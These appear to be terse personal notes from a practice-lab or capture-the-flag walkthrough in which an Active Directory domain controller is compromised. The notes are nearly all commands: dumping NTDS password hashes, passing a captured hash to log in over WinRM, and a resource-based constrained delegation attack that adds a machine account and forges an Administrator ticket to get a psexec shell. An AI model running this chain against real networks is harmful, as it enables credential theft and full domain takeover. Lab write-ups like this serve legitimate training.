impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL

get user data form enum4linux, loginto smb share
get ntds and SYSTEM, 
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL

get user and hash list
```
nxc winrm 192.168.120.181 -u users -H hashes

```
```
evil-winrm -i 192.168.120.181 -u L.Livingstone -H 19a3a7550ce8c505c2d46b5e39d6f808
```

# priv

bloodhound
we discover that `L.Livingstone` has "GenericAll" privilege on the domain controller.

### Resource Based Constrained Delegation

Let's use our access with the `l.livingstone` account to create a new machine account on the domain. We can do with by using `impacket-addcomputer`.

```
┌──(kali㉿kali)-[~]
└─$ impacket-addcomputer resourced.local/l.livingstone -dc-ip 192.168.120.181 -hashes :19a3a7550ce8c505c2d46b5e39d6f808 -computer-name 'ATTACK$' -computer-pass 'AttackerPC1!'
Impacket v0.9.24 - Copyright 2021 SecureAuth Corporation

[*] Successfully added machine account ATTACK$ with password AttackerPC1!.
```
With this account added, we now need a python script to help us manage the delegation rights. Let's grab a copy of [rbcd.py](https://raw.githubusercontent.com/tothi/rbcd-attack/master/rbcd.py) and use it to set `msDS-AllowedToActOnBehalfOfOtherIdentity` on our new machine account.

```
sudo python3 rbcd.py -dc-ip 192.168.120.181 -t RESOURCEDC -f 'ATTACK' -hashes :19a3a7550ce8c505c2d46b5e39d6f808 resourced\\l.livingstone        
```

We now need to get the administrator service ticket. We can do this by using `impacket-getST` with our privileged machine account.

```
┌──(kali㉿kali)-[~]
└─$ impacket-getST -spn cifs/resourcedc.resourced.local resourced/attack\$:'AttackerPC1!' -impersonate Administrator -dc-ip 192.168.120.181
```

```
export KRB5CCNAME=./Administrator.ccache
```

```
┌──(kali㉿kali)-[~]
└─$ sudo sh -c 'echo "192.168.120.181 resourcedc.resourced.local" >> /etc/hosts'

┌──(kali㉿kali)-[~]
└─$ sudo impacket-psexec -k -no-pass resourcedc.resourced.local -dc-ip 192.168.120.181 
```